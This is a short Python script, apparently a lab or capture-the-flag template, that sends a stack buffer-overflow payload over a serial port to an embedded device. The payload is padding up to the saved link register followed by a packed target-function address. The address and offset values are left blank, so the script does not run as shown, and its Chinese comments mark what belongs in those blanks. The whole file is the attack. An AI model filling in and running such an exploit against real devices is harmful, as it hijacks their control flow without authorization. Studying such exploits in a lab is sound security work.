import serial, struct, time

PORT = '/dev/ttyACM0'
ALA  =            # ala 位址
OFFSET =                 # buf[0] 到 saved LR

payload = b'A' * OFFSET + struct.pack('<I', ALA)
print("payload:", payload.hex(), f"({len(payload)} bytes)")

with serial.Serial(PORT, timeout=0.5) as p:
    time.sleep(0.2)
    p.write(payload)
    time.sleep(0.3)
    print(p.read(200).decode(errors='replace'))
